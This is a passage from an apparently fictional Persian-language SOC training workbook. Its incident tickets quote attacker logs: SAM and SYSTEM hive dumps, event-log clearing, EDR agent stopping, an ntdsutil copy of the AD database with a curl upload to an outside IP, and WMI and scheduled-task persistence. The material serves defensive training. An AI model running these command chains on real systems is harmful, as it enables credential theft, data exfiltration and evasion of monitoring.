| 02:24:52 | 504 | 3 | ‏Agent disconnected: 'WS01-any' |
| 06:31:20 | ‏(built-in agent started) | 3 | ‏Agent started: 'WS01->any' |
| 06:31:40 | 103111 | 12 | ‏L3-01: scheduled task runs script from writable folder: `cmd.exe /c C:\ProgramData\Microsoft\WinSAT2\ws.cmd` as NT AUTHORITY\SYSTEM |

‏E2 : ‏archives ‏WS01، 01:41 تا 02:14:41، فشرده.

```text
01:41:10  4624  type 3  NTLM  CORP\hd.ops  ipAddress 10.10.99.5  workstationName WIN-7Q2K9
01:41:12  7045  service XkPqLmWz  ImagePath: %COMSPEC% /Q /c echo whoami ^> \\127.0.0.1\C$\__out 2^>^&1 ...
01:44:05  Sysmon 1  services.exe -> cmd.exe /Q /c whoami /all   user NT AUTHORITY\SYSTEM
01:52:20  Sysmon 1  cmd.exe -> nltest.exe /dclist:corp.internal
01:52:41  Sysmon 1  cmd.exe -> net.exe group "domain admins" /dom
01:58:30  Sysmon 1  cmd.exe -> reg.exe save HKLM\SAM C:\Windows\Temp\s.dat /y
01:58:33  Sysmon 1  cmd.exe -> reg.exe save HKLM\SYSTEM C:\Windows\Temp\y.dat /y
02:14:07  Sysmon 1  cmd.exe -> wevtutil.exe cl Security          ; Security 1102 (SubjectUserName hd.ops)
02:14:08  Sysmon 1  cmd.exe -> wevtutil.exe cl System            ; System 104
02:14:09  Sysmon 1  cmd.exe -> wevtutil.exe cl Microsoft-Windows-Sysmon/Operational ; System 104
02:14:40  Sysmon 1  cmd.exe -> sc.exe stop WazuhSvc
02:14:41  (last event from WS01)
```

‏E3 : ‏Zeek روی so01.

```text
2027-10-26T02:03:10Z  files.log  10.10.10.21 -> 10.10.99.5  source SMB  filename \Windows\Temp\s.dat  seen_bytes 65536
2027-10-26T02:03:12Z  files.log  10.10.10.21 -> 10.10.99.5  source SMB  filename \Windows\Temp\y.dat  seen_bytes 13107200
2027-10-26T02:20:44Z  conn.log   10.10.99.5:51190 -> 10.10.10.21:445  duration 611.2  orig_bytes 4,220  resp_bytes 18,904
2027-10-26T02:31:02Z  conn.log   (no further 10.10.99.5 <-> 10.10.10.21 sessions until 07:00)
```

‏E4 : خلاصه‌ی EvtxHunter، 07:20Z، روی WS01.

| ‏channel | اولین رکورد | آخرین رکورد | تعداد |
|---|---|---|---|
| ‏Security | 2027-10-26 02:14:07 ‏(1102) | 07:20:05 | 2,914 |
| ‏System | 2027-10-26 02:14:08 ‏(104) | 07:19:58 | 611 |
| ‏Microsoft-Windows-Sysmon/Operational | 2027-10-26 02:14:09 | 07:20:06 | 5,802 |
| ‏Windows PowerShell | 2027-10-12 08:01:44 | 07:18:40 | 1,233 |
| ‏Microsoft-Windows-PowerShell/Operational | 2027-10-12 08:01:44 | 07:18:41 | 4,410 |
| ‏Microsoft-Windows-TaskScheduler/Operational | 2027-10-14 10:22:10 | 07:15:00 | 3,880 |

‏E5 : چند رکورد محلی بعد از 02:14:41، از همان collection.

```text
02:15:02  Sysmon 1  cmd.exe -> schtasks.exe /create /tn "\Microsoft\Windows\Maintenance\WinSAT2" /sc onstart /ru SYSTEM /tr "C:\ProgramData\Microsoft\WinSAT2\ws.cmd" /f
02:15:03  Security 4698  \Microsoft\Windows\Maintenance\WinSAT2   SubjectUserName hd.ops
02:16:40  Sysmon 11  cmd.exe -> C:\ProgramData\Microsoft\WinSAT2\ws.cmd
02:19:55  Sysmon 1  cmd.exe -> cmd.exe /c del /q C:\Windows\Temp\s.dat C:\Windows\Temp\y.dat
02:30:58  Security 4634  logoff  hd.ops  logonId 0x2e41b7c
06:29:51  System 1074  restart on behalf of user CORP\hd.ops, comment "HD-5512 slow PC" (remote shutdown by n.jafari)
06:31:18  System 7036  Wazuh service entered the running state
06:31:40  Sysmon 1  svchost.exe (Schedule) -> cmd.exe /c C:\ProgramData\Microsoft\WinSAT2\ws.cmd
```

‏E6 : ‏`ossec.log` ‏agent روی WS01.

```text
2027/10/26 02:14:40 wazuh-agent: INFO: Received stop signal. Exiting...
2027/10/26 06:31:18 wazuh-agent: INFO: Started (pid: 2216).
2027/10/26 06:31:19 wazuh-logcollector: INFO: (1950): Analyzing event log: 'Security'.
```

‏E7 : ‏DC01، archives.

```text
01:41:09  4776  DC01  TargetUserName hd.ops  Workstation WIN-7Q2K9  Status 0x0
```

**چه چیزی تحویل بدهی**

1. هر دو یادداشت را رد یا تأیید کن. کدام بازه واقعاً بی‌شاهد است؟
2. ‏timeline کامل را از دو منبع با هم بساز.
3. ‏verdict، scope و اولین سه اقدام. reimage را هم تصمیم بگیر.
4. چه detection و چه تنظیمی باید این را زودتر و کامل‌تر نشان می‌داد؟

---

### T-2305 : «هیچ بدافزاری نیست، پس حادثه‌ای نیست»

سطح : 3 از 5. فصل‌های مرتبط : L3-04، L3-05، L3-02، L3-09.
تاریخ : چهارشنبه 2027-11-03.

**شکایت یا alert**

‏b.tehrani در 2027-11-03 ساعت 08:40Z :

```text
ESCALATION  T-2305  2027-11-03 08:40Z  from b.tehrani
Last night two alerts on DC01 (103330, 103320) were closed by s.karimi as "AD maintenance by t0.n.amini".
CTI asked the malware team to look at it. Their answer: "no sample, nothing to analyze".
Velociraptor hash sweep H.L310B with the full MISP sha256 list: 0 rows on all clients.
YARA (L3-05 rules + L3-04 devsync.yar): 0. Defender: no 1116/1117 anywhere.
I want to close it as benign. Please confirm.
```

**محیط**

‏DC01، agent 001. WS02، agent 014، کاربر s.rahimi.
‏t0.n.amini تنها admin ‏Tier 0 روزمره است. هیچ change ای برای 2027-11-02 ثبت نشده.
‏rule ‏103110 (curl با `-k`) در L3-02 در 2027-04-09 ‏retire شد و با overwrite به level 0 رفت.
طبق L1-07 (KB5067470) ‏WMIC روی WS02 با 24H2 دیگر نیست. پس اجرای از راه دور با PowerShell و CIM انجام شده، نه با wmic.exe.

‏**evidence داده‌شده**

‏E1 : دو alert بسته‌شده.

```text
2027-11-02T22:52:14Z  103330  L8   DC01  vssadmin/ntdsutil on DC: ntdsutil.exe "ac i ntds" "ifm" "create full C:\ProgramData\Microsoft\Crypto\ifm" q q
                                         user CORP\t0.n.amini  parent C:\Windows\System32\wbem\WmiPrvSE.exe
2027-11-02T23:05:41Z  103320  L10  DC01  WmiPrvSE -> powershell.exe -NoP -NonI -c "Compress-Archive -Path C:\ProgramData\Microsoft\Crypto\ifm -DestinationPath C:\ProgramData\Microsoft\Crypto\rsa.zip -Force"
s.karimi note (23:31Z): t0.n.amini is Tier 0 admin, IFM = AD backup, maintenance. Closed BTP.
```

‏E2 : ‏archives، WS02 و DC01.

```text
22:44:31  WS02  Sysmon 1  explorer.exe -> powershell.exe -NoP -W Hidden        user CORP\s.rahimi
22:47:02  WS02  Sysmon 1  powershell.exe -> nltest.exe /dclist:corp.internal    user CORP\s.rahimi
22:47:30  WS02  Sysmon 1  powershell.exe -> net.exe group "domain admins" /dom  user CORP\s.rahimi
22:52:10  WS02  4648  SubjectUserName s.rahimi  TargetUserName t0.n.amini  TargetServerName DC01.corp.internal  ProcessName ...\powershell.exe
22:52:11  DC01  4624  type 3  Kerberos  t0.n.amini  ipAddress 10.10.10.22
22:52:14  DC01  Sysmon 1  WmiPrvSE.exe -> ntdsutil.exe "ac i ntds" "ifm" "create full C:\ProgramData\Microsoft\Crypto\ifm" q q
23:05:41  DC01  Sysmon 1  WmiPrvSE.exe -> powershell.exe ... Compress-Archive ...
23:14:02  DC01  Sysmon 1  WmiPrvSE.exe -> curl.exe -sk -T C:\ProgramData\Microsoft\Crypto\rsa.zip https://10.10.99.5/u/rsa.zip
          final rule 103110 (level 0, RETIRED by L3-02)
23:19:30  DC01  Sysmon 1  WmiPrvSE.exe -> powershell.exe -NoP -NonI -c "Remove-Item -Recurse -Force C:\ProgramData\Microsoft\Crypto\ifm,C:\ProgramData\Microsoft\Crypto\rsa.zip"
          rule 103320, merged by s.karimi into the same closed ticket
```

‏E3 : ‏Zeek.

```text
2027-11-02T23:14:02.611Z  conn  CkP2aR9vT4qWn8Lz1  10.10.10.10:52811 -> 10.10.99.5:443  tcp  ssl
                          duration 41.702  orig_bytes 61,903,442  resp_bytes 4,118  conn_state SF
2027-11-02T23:14:02.640Z  ssl   CkP2aR9vT4qWn8Lz1  server_name -   (no SNI, IP literal)  validation self signed
```

‏E4 : ‏t0.n.amini، تماس تلفنی 2027-11-03 09:05Z (out-of-band، با شماره‌ی ثبت‌شده در HR).

```text
"I did not run any IFM. Yesterday at 15:30 I helped s.rahimi on WS02 with a mapped drive.
 I used RunAs with my t0 account on her PC because the share needed admin rights. Then I went home."
```

‏E5 : تیم بدافزار و Velociraptor.

```text
Malware team: no file to analyze. All binaries in E2 are signed Microsoft system binaries.
H.L310B Custom.Lab.Generic.HashSweep  clients: DC01, WS01, WS02, SRV-LNX01, ANL01   rows: 0
Defender (all hosts): no 1116, no 1117 since 2027-10-28
```

**چه چیزی تحویل بدهی**

1. ‏verdict و severity، با دلیل.
2. ‏attack chain با ATT&CK v20.1. «بدافزار» در این حادثه کجاست؟
3. چه چیزی از دست رفته و این برای بقیه‌ی پرونده چه معنی‌ای دارد؟
4. سه اقدام اول، و چرا خلاصه‌ی «no malware» ابزار اشتباهی را برای این سؤال به کار برده.
5. کدام تصمیم detection engineering در گذشته این را کور کرد؟

---

### T-2306 : «‏EXE امضاشده است، VirusTotal صفر است»

سطح : 3 از 5. فصل‌های مرتبط : L3-05، L3-03، L3-04.
تاریخ : چهارشنبه 2027-11-10.

**شکایت یا alert**

‏alert بسته‌شده، که b.tehrani در بازبینی کیفیت هفتگی دوباره باز کرده :

```text
2027-11-10T09:12:44Z  103340  L12  WS01
  L3-03 (S06): DLL from user profile loaded: C:\Users\m.ahmadi\AppData\Local\PDFView\version.dll
  image C:\Users\m.ahmadi\AppData\Local\PDFView\PDFViewUpdate.exe
s.karimi note (09:31Z): PDFViewUpdate.exe signed by "PDFView Software Ltd" (valid), VT 0/72 for the EXE hash,
                        known PDF software, user installed it. FP. Closed.
b.tehrani note (2027-11-10 15:10Z): reopening. Something is off. Please review.
```

**محیط**

‏WS01، agent 013، کاربر m.ahmadi.
‏fragment ‏Sysmon 7 فصل L3-03 ادغام شده. rule ‏103340 از L3-03 است.
فرض این ticket : PDFView یک نرم‌افزار ساختگی است. نسخه‌ی رسمی 6.2.1 در بسته‌ی فروشنده این فایل‌ها را دارد : `PDFViewUpdate.exe`، `pdfview.exe`، `pvcore.dll`.

‏**evidence داده‌شده**

‏E1 : ‏Sysmon 11 و 15، دانلود و استخراج.

```text
09:10:58  Sysmon 11  msedge.exe -> C:\Users\m.ahmadi\Downloads\PDFView_Portable_2027.zip
09:10:58  Sysmon 15  ...\PDFView_Portable_2027.zip:Zone.Identifier
                     ZoneId=3  HostUrl=https://pdfview-portable.example/dl/PDFView_Portable_2027.zip
09:11:52  Sysmon 11  cmd.exe -> C:\Users\m.ahmadi\AppData\Local\PDFView\PDFViewUpdate.exe
09:11:52  Sysmon 11  cmd.exe -> C:\Users\m.ahmadi\AppData\Local\PDFView\version.dll
09:11:52  Sysmon 11  cmd.exe -> C:\Users\m.ahmadi\AppData\Local\PDFView\pv.dat
09:11:51  Sysmon 1   explorer.exe -> cmd.exe /c "C:\Users\m.ahmadi\Downloads\PDFView_Portable_2027\install.cmd"
```

‏E2 : ‏Sysmon 1.

```text
09:12:43.207  Sysmon 1  ProcessId 7340
  Image             : C:\Users\m.ahmadi\AppData\Local\PDFView\PDFViewUpdate.exe
  OriginalFileName  : PDFViewUpdate.exe
  Company           : PDFView Software Ltd
  Hashes            : SHA256=4B7E0C19...A2F1
  ParentImage       : C:\Windows\System32\cmd.exe
  CommandLine       : "C:\Users\m.ahmadi\AppData\Local\PDFView\PDFViewUpdate.exe" /silent
  User              : CORP\m.ahmadi   IntegrityLevel Medium
```

‏E3 : ‏Sysmon 7 برای PID 7340، به ترتیب.

| زمان | ‏ImageLoaded | ‏Signed | ‏Signature | ‏SignatureStatus |
|---|---|---|---|---|
| 09:12:43.260 | ‏`C:\Users\m.ahmadi\AppData\Local\PDFView\version.dll` | false | – | Unavailable |
| 09:12:44.391 | ‏`C:\Windows\System32\version.dll` | true | Microsoft Windows | Valid |
| 09:12:44.402 | ‏`C:\Windows\System32\winhttp.dll` | true | Microsoft Windows | Valid |

‏E4 : ‏Sysmon 13 و 3.

```text
09:12:45  Sysmon 13  Image ...\PDFView\PDFViewUpdate.exe
          TargetObject HKU\S-1-5-21-1004336348-1177238915-682003330-1141\Software\Microsoft\Windows\CurrentVersion\Run\PDFView Update
          Details "C:\Users\m.ahmadi\AppData\Local\PDFView\PDFViewUpdate.exe" /silent
          alert 101720 L12 (L1-07 Run key) -> auto-merged into the 103340 ticket, closed with it
09:12:47  Sysmon 3   PDFViewUpdate.exe  10.10.10.21:50644 -> 10.10.99.5:443  tcp
09:14:48  Sysmon 3   PDFViewUpdate.exe  10.10.10.21:50661 -> 10.10.99.5:443
09:16:46  Sysmon 3   PDFViewUpdate.exe  10.10.10.21:50679 -> 10.10.99.5:443
  ... 191 connections until 15:30, median interval 119 s
```

‏E5 : ‏hash‌ها.

```text
PDFViewUpdate.exe  SHA256 4B7E0C19...A2F1  = vendor release 6.2.1 (vendor page hash list), VT 0/72
version.dll        SHA256 9C0D58E2...71B4  VT: not found
pv.dat             SHA256 1F6A2D93...0C55  binary blob, entropy 7.62
```

‏E6 : ‏triage ایستای `version.dll` روی REMnux در MAL-NET، با `L3-05-pe-deep.py`.

```text
file       : version.dll  (PE32+ DLL, 61,440 bytes)  compile 2027-11-08 21:40:12
exports    : 17
  GetFileVersionInfoA      -> forwarder C:\Windows\System32\version.GetFileVersionInfoA
  GetFileVersionInfoW      -> forwarder C:\Windows\System32\version.GetFileVersionInfoW
  VerQueryValueW           -> forwarder C:\Windows\System32\version.VerQueryValueW
  ... (14 more forwarders)
imports    : KERNEL32 (CreateFileW, ReadFile, VirtualAlloc, CreateThread), WINHTTP (WinHttpOpen, WinHttpSendRequest, ...),
             ADVAPI32 (RegSetValueExW)
strings    : "pv.dat", "PDFView Update", "/silent"
signature  : none
```

```text
python3 L3-05-config-extract.py xorscan pv.dat
key 0x5a : printable run at 0x40: "10.10.99.5:443|/api/v1/s|120|20"
```

**چه چیزی تحویل بدهی**

1. ‏verdict. یادداشت Tier 1 کجا اشتباه است؟
2. چه چیزی در این process مخرب است و چه چیزی نیست؟ E3 ردیف دوم چه می‌گوید؟
3. ‏ATT&CK، scope و سه اقدام اول. قاعده‌های handling نمونه را هم بنویس.
4. ‏detection و تغییر در ADS rule ‏103340.

---

### T-2307 : «‏task را دو بار پاک کردم، باز برگشت»

سطح : 4 از 5. فصل‌های مرتبط : L3-01، L3-04، L3-02.
تاریخ : سه‌شنبه 2027-11-09.

**شکایت یا alert**

‏b.tehrani در 2027-11-09 ساعت 09:20Z :

```text
ESCALATION  T-2307  2027-11-09 09:20Z  from b.tehrani
WS02: task \OneDriveSyncHealth is back again (third time) at 09:00:03Z.
First seen Fri 2027-11-05 09:00. I deleted the task and C:\ProgramData\OneDriveSync\h.ps1 on 11-05 09:40 and on Mon 11-08 09:35.
(WS02 was powered off over the weekend.)
4698 says created by WS02$ (SYSTEM). No user logged on at 09:00 today.
Velociraptor hash sweep for h.ps1 (hash from 11-05): 0 rows (file content changes every day?).
Is this a Windows bug? Should I reimage?
```

**محیط**

‏WS02، agent 014، کاربر s.rahimi.
‏agent.conf گروه `windows` از L1-07 channel ‏`Microsoft-Windows-WMI-Activity/Operational` را هم دارد.
‏L1-07 برای Sysmon 20 و 21 دو rule دارد : 101728 و 101729، هر دو level 12.
‏CHG-2027-082 (2027-09-20) : ‏CorpInventory 2.0 برای پایش سخت‌افزار یک WMI subscription دائمی به نام `CorpInvHwWatch` ثبت می‌کند. rollout را helpdesk با حساب hd.ops از راه دور انجام داد.

‏**evidence داده‌شده**

‏E1 : ‏4698 امروز.

```text
2027-11-09T09:00:03Z  WS02  Security 4698
  SubjectUserName  : WS02$     SubjectDomainName : CORP     SubjectLogonId : 0x3e7
  TaskName         : \OneDriveSyncHealth
  TaskContent (action, trigger, principal):
    <Exec><Command>powershell.exe</Command><Arguments>-NoP -W Hidden -File C:\ProgramData\OneDriveSync\h.ps1</Arguments></Exec>
    <TimeTrigger><Repetition><Interval>PT30M</Interval></Repetition>...</TimeTrigger>
    <Principal><UserId>S-1-5-18</UserId><RunLevel>HighestAvailable</RunLevel></Principal>
alert: 101726 L13 (L1-07, task runs hidden/encoded PowerShell)
```

‏E2 : ‏Sysmon 1 امروز، 09:00:01 تا 09:00:03.

```text
09:00:01.118  ProcessId 6604  ParentImage C:\Windows\System32\wbem\WmiPrvSE.exe (ParentProcessId 3920)
              Image C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe   User NT AUTHORITY\SYSTEM
              CommandLine powershell.exe -NoP -NonI -W Hidden -enc JABwAD0AJwBDADoAXABQAHIAbwBnAHIAYQBtAEQAYQB0AGEA...
              alert: 103252 L13 (L3-02: encoded PowerShell started by WmiPrvSE.exe)
09:00:02.540  ParentImage ...\powershell.exe (6604)  Image C:\Windows\System32\schtasks.exe
              CommandLine schtasks.exe /create /tn \OneDriveSyncHealth /sc minute /mo 30 /ru SYSTEM /tr "powershell.exe -NoP -W Hidden -File C:\ProgramData\OneDriveSync\h.ps1" /f
09:00:02.611  Sysmon 11  powershell.exe (6604) -> C:\ProgramData\OneDriveSync\h.ps1
```

متن decode‌شده‌ی `-enc` (کوتاه‌شده) :

```text
$p='C:\ProgramData\OneDriveSync';New-Item $p -ItemType Directory -Force|Out-Null;
$b=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<embedded h.ps1>'))+"`n# $(Get-Date -f yyyyMMdd)";
Set-Content "$p\h.ps1" -Value $b; schtasks /create /tn \OneDriveSyncHealth ... /f
```

‏E3 : ‏alert‌های 103252 در هفته‌ی گذشته.

```text
2027-11-05T09:00:01Z  103252  L13  WS02  -> merged by s.karimi into T-2307 ("same task issue")
2027-11-08T09:00:01Z  103252  L13  WS02  -> merged into T-2307
2027-11-09T09:00:01Z  103252  L13  WS02  -> merged into T-2307
```

‏E4 : جست‌وجو در archives : `agent.name:WS02 and data.win.system.eventID:(19 or 20 or 21)`.

```text
2027-11-04T14:22:31Z  Sysmon 19  WmiEventFilter activity detected   Operation Created   User CORP\hd.ops
    EventNamespace "root\\cimv2"  Name "OneDriveSyncFilter"
    Query "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_LocalTime' AND TargetInstance.Hour = 9 AND TargetInstance.Minute = 0"
2027-11-04T14:22:32Z  Sysmon 20  WmiEventConsumer activity detected  Operation Created  User CORP\hd.ops
    Name "OneDriveSyncConsumer"  Type "Command Line"
    Destination "powershell.exe -NoP -NonI -W Hidden -enc JABwAD0AJwBDADoAXABQAHIAbwBnAHIAYQBtAEQAYQB0AGEA..."
2027-11-04T14:22:33Z  Sysmon 21  WmiEventConsumerToFilter activity detected  Operation Created  User CORP\hd.ops
    Consumer "CommandLineEventConsumer.Name=\"OneDriveSyncConsumer\""  Filter "__EventFilter.Name=\"OneDriveSyncFilter\""
final rule for event 20: 109001 level 0   final rule for event 21: 109002 level 0   event 19: no custom rule
```

‏E4b : در `/var/ossec/etc/rules/local_rules.xml` روی manager.

```xml
<!-- TEMP: CorpInventory 2.0 rollout noise (hd.ops pushes CorpInvHwWatch). remove after rollout. rn 2027-09-24 -->
<rule id="109001" level="0">
  <if_sid>101728</if_sid>
  <field name="win.eventdata.user" type="pcre2">(?i)^CORP\\hd\.ops$</field>
  <description>suppress CorpInventory WMI consumer</description>
</rule>
<rule id="109002" level="0">
  <if_sid>101729</if_sid>
  <field name="win.eventdata.user" type="pcre2">(?i)^CORP\\hd\.ops$</field>
  <description>suppress CorpInventory WMI binding</description>
</rule>
```

‏detection inventory ‏(L3-02) هیچ ردیفی برای 109001 و 109002 ندارد.

‏E5 : ‏archives، 2027-11-04.

```text
14:22:20  WS02  4624  type 3  Kerberos  CORP\hd.ops  ipAddress 10.10.10.21
14:22:20  WS02  4672  special privileges assigned  hd.ops
14:22:39  WS02  4634  logoff  hd.ops
```

‏E6 : ‏Velociraptor، artifact ‏`Windows.Persistence.PermanentWMIEvents` روی WS02، امروز 09:40Z.

| ‏ConsumerName | ‏ConsumerType | ‏FilterName | ‏Namespace |
|---|---|---|---|
| OneDriveSyncConsumer | CommandLineEventConsumer | OneDriveSyncFilter | root/subscription |
| SCM Event Log Consumer | NTEventLogEventConsumer | SCM Event Log Filter | root/subscription |

‏E7 : ‏archives، channel ‏`Microsoft-Windows-WMI-Activity/Operational` روی WS02 (بدون هیچ alert).

```text
2027-11-04T14:22:33Z  EventID 5861  Namespace = //./root/subscription; Eventfilter = OneDriveSyncFilter (refer to its activate eventid:5859);
  Consumer = CommandLineEventConsumer="OneDriveSyncConsumer"; PossibleCause = Binding EventFilter: ...
```

**چه چیزی تحویل بدهی**

1. چه چیزی task را برمی‌گرداند؟ زنجیره را کامل بنویس.
2. چرا hash sweep صفر داد؟
3. ترتیب درست eradication. چرا ترتیب مهم است؟ ردیف دوم E6 را چه می‌کنی؟
4. ‏scope : سؤال‌هایی که E5 باز می‌کند.
5. ‏detection و تغییر داده.

---

### T-2308 : «‏compromise assessment : همه‌ی endpoint‌ها تمیزند»

سطح : 4 از 5. فصل‌های مرتبط : L3-04، L3-06، L3-08.
تاریخ : چهارشنبه 2027-11-24.

**شکایت یا alert**

```text
2027-11-24T08:52:41Z  103630  L12  WS02  PowerShell with DeviceSync UA (L3-06):
  Invoke-WebRequest -Uri https://devicesync-cdn.example/u -UserAgent "DeviceSync/2.3 (+health)" ...
Manager (09:15Z): "Yesterday at 16:00 we sent the board CA-2027-04: 'no endpoint compromised'.
                   One day later this? Was the report wrong, or is this a new infection?"
```

**محیط**

‏compromise assessment ‏CA-2027-04 بعد از گزارش VendorX درباره‌ی DeviceSync 2.3 خواسته شد. کار با Velociraptor انجام شد.
پیش‌فرض expiry ‏hunt در Velociraptor یک هفته است (L3-04).
‏s.rahimi از 2027-11-13 تا 2027-11-23 مرخصی بود.

‏**evidence داده‌شده**

‏E1 : خلاصه‌ی CA-2027-04 (2027-11-23 16:00Z)، r.navidi.

```text
Scope    : all endpoints with a Velociraptor client
Method   : hunt H.L310C = Custom.Lab.Generic.HashSweep (VX-217 2.1/2.3 sha256 from MISP event 2541)
           + Windows.System.TaskScheduler (filter \DeviceSync*)  ; labels: none (all clients)
Result   : 4/4 clients completed, 0 rows
Verdict  : no endpoint compromised. Confidence high.
```

‏E2 : نمای hunt در VR01.

```text
Hunt ID      : H.L310C
Created      : 2027-11-16T10:05:12Z      Started : 2027-11-16T10:06:00Z
Expires      : 2027-11-23T10:05:12Z
State        : STOPPED (expired)
Scheduled    : 4      Completed : 4      Errors : 0
```

‏E3 : ‏notebook روی VR01، امروز 09:30Z.

```text
SELECT client_id, os_info.hostname AS Host, timestamp(epoch=last_seen_at) AS LastSeen FROM clients()

client_id        Host        LastSeen
C.11ad...e4      DC01        2027-11-24T09:29:58Z
C.3f9a...2b      WS01        2027-09-16T19:38:02Z
C.51e0...7a      WS01        2027-11-24T09:29:51Z
C.7c1d...8e      WS02        2027-09-16T19:39:11Z
C.a8f3...19      WS02        2027-11-24T09:29:44Z
C.9b2e...4a      SRV-LNX01   2027-11-24T09:29:57Z
C.d044...c1      ANL01       2027-11-24T09:29:40Z
```

```text
SELECT ClientId, Flow.session_id, Flow.state FROM hunt_flows(hunt_id="H.L310C")

C.11ad...e4   F.L310C.11   FINISHED
C.51e0...7a   F.L310C.51   FINISHED
C.9b2e...4a   F.L310C.9b   FINISHED
C.d044...c1   F.L310C.d0   FINISHED
```

‏E4 : ‏Wazuh، agent 014 ‏(WS02).

```text
2027-11-12T17:12:40Z  504  Wazuh agent disconnected  (agent 014, WS02)
2027-11-24T08:32:05Z  agent 014 reconnected (keepalive)
```

‏E5 : ‏archives، WS02، 2027-11-12.

```text
16:38:20  Sysmon 1   msedge.exe -> ... H2_Bonus_Statement.html opened from Downloads (L3-06 delivery shape)
16:41:09  Security 4698  \DeviceSyncUpdate  action: powershell -NoP -W Hidden -File C:\ProgramData\DeviceSync\cache\devsync.ps1
          alert 101726 L13 -> closed 2027-11-15 by s.karimi: "OneDrive repair HD-5531" (HD-5531 is a printer ticket on WS01)
16:41:12  Sysmon 11  C:\ProgramData\DeviceSync\cache\devsync.ps1
17:01:58  Sysmon 1   shutdown.exe /s /t 0   user CORP\s.rahimi
```

‏E6 : فهرست کامپیوترها.

```text
AD computers (enabled)      : DC01 EX01 WS01 WS02 SRV-LNX01 ANL01 VR01 MISP01 HIVE01 SHUF01
Wazuh agents active today   : 001 003 005 006 009 010 011 012 013 014
Velociraptor clients (live) : DC01 WS01 WS02 SRV-LNX01 ANL01
```

**چه چیزی تحویل بدهی**

1. گزارش دیروز غلط بود یا عفونت تازه است؟ با evidence ثابت کن.
2. عدد «4/4» دقیقاً چه چیزی را شمرده و چه چیزی را نه؟
3. ‏scope درست CA-2027-04 چه بود؟ جدول پوشش را بنویس.
4. اصلاح گزارش برای board، containment برای WS02، و تغییر روش برای hunt‌های بعدی.

---

### T-2309 : «گزارش می‌گوید یک دولت پشت حمله است»

سطح : 4 از 5. فصل‌های مرتبط : L3-06، L3-01.
تاریخ : سه‌شنبه 2027-11-30.

**شکایت یا alert**

```text
From: CEO office   2027-11-30 08:10Z
VendorY says the DeviceSync attacks are by a foreign government ("APT-Sandglass").
Our insurer meeting is on Thursday. I need one sentence: who attacked us?
Draft from the SOC (INT-2027-022, r.navidi) is attached. Please approve today.
```

**محیط**

‏MISP01 ‏(L3-06). ‏intel requirement فعال : ‏PIR-2 «چه کسی و با چه انگیزه‌ای DeviceSync را علیه ما استفاده می‌کند».
داوری‌های فعلی L3-06 : ‏J2 «پشت DeviceSync 2.3 احتمالاً VX-217 است، اطمینان متوسط»، ‏J4 «احتمالاً ظرف 30 روز دوباره هدف می‌گیرند».
‏VX-217 یک نام‌گذاری داخلی برای cluster است، نه یک هویت.

‏**evidence داده‌شده**

‏E1 : خلاصه‌ی SR-2027-31 از VendorY (فروشنده‌ی ساختگی).

```text
Title      : APT-Sandglass expands DeviceSync operations to Middle East SMEs
Assessment : "We assess with HIGH confidence that DeviceSync is operated by APT-Sandglass, a state-sponsored group."
Basis      :
  B1  C2 IP 203.0.113.77 was used by Sandglass in 2025 (our telemetry)
  B2  operators use chisel for tunneling, a known Sandglass tool
  B3  the Base64 + single-byte XOR string routine matches Sandglass loader "SANDPIPE"
  B4  operator activity 05:00-13:00 UTC, consistent with UTC+04:00 working hours
  B5  "sensitive sources" confirm
TLP        : CLEAR
```

‏E2 : ‏pivot روی 203.0.113.77 در MISP01 و passive DNS (خروجی خلاصه).

```text
203.0.113.77   ASN 64511 "FastVPS-Hosting"   type: shared VPS, hourly billing
pDNS 2025-01 .. 2027-11 : 214 distinct domains resolved to this IP
  2025-03 : sandglass-update.example (VendorY 2025 report)
  2026-06..2026-09 : 31 unrelated domains (shops, a game server, phishing kits of 3 other clusters)
  2027-09..2027-11 : sync-health.example, devicesync-cdn.example (VX-217)
```

‏E3 : مقایسه‌ی کد، از تیم بدافزار (L3-05، روی REMnux).

```text
VX-217 devsync.ps1 string routine : 23 lines, identical (whitespace aside) to function "Unprotect-Str"
  in public GitHub repo "ps-obfuscation-snippets" (MIT license, 1.9k stars, published 2024-02)
GitHub code search: same function in 140+ public repos
chisel: open-source tunneling tool, public releases on GitHub
```

‏E4 : زمان فعالیت اپراتور در ticket‌های خود ما (T-2141، T-2155، T-2308).

```text
hands-on-keyboard events (n=37) : 06:10-14:40 UTC, Sun-Thu, none on Fri
```

‏E5 : خبر.

```text
TechNewsDaily 2027-11-29 "State hackers hit Middle East firms with fake sync tool"
  sources: "according to VendorY"   (no other source)
```

‏E6 : ‏draft ‏INT-2027-022 از r.navidi.

```text
BLUF: We were attacked by APT-Sandglass, a state actor (HIGH confidence, per VendorY and press).
Recommendations: (1) inform insurer that this was a state-backed attack, (2) buy VendorY premium feed,
                 (3) block all 214 domains of 203.0.113.77.
```

‏E7 : یک بند از بیمه‌نامه‌ی سایبری (نقل به مضمون، ساختگی).

```text
Exclusion 4.2: losses arising from "cyber operations carried out by or on behalf of a state" are not covered,
where attribution is supported by the government of the affected country or by "reasonable evidence".
```

**چه چیزی تحویل بدهی**

1. هر کدام از B1 تا B5 را ارزیابی کن : چه وزنی دارد و چرا.
2. داوری خودت را با ACH یا Diamond model بنویس. سطح اطمینان چیست؟
3. ‏BLUF درست برای CEO، یک یا دو جمله.
4. با سه توصیه‌ی E6 چه می‌کنی؟ ریسک توصیه‌ی (1) چیست؟
5. ‏attribution کدام اقدام دفاعی ما را عوض می‌کند؟

---

### T-2310 : «‏mail از نیمه‌شب قطع است»

سطح : 4 از 5. فصل‌های مرتبط : L3-07، L3-06، L3-08.
تاریخ : چهارشنبه 2027-12-08.

**شکایت یا alert**

```text
Helpdesk call 2027-12-08 07:30Z (n.jafari):
"Outlook disconnected for everyone since ~23:25 last night. EX01 pings fail from the LAN.
 On the Hyper-V console EX01 is running. Users are very angry, CEO too."
```

**محیط**

‏HIVE01، SHUF01 و glue ‏`l307-soar.json` از L3-07.
طراحی L3-07 : فقط WS01 و WS02 قابل isolation خودکار بودند. regex ‏`^WS\d{2}$`، فهرست protected_hosts، ‏RBAC کاربر soar-ar محدود به agent 002 و 004، script فقط روی WS01 و WS02. در User Input، ‏timeout یعنی deny.
‏EX01 در L3-08 جزو crown jewel‌هاست.

‏**evidence داده‌شده**

‏E1 : ‏alert‌ها روی manager.

```text
2027-12-07T23:06:31Z  103620  L12  wazuh (data.source.agent_name EX01)
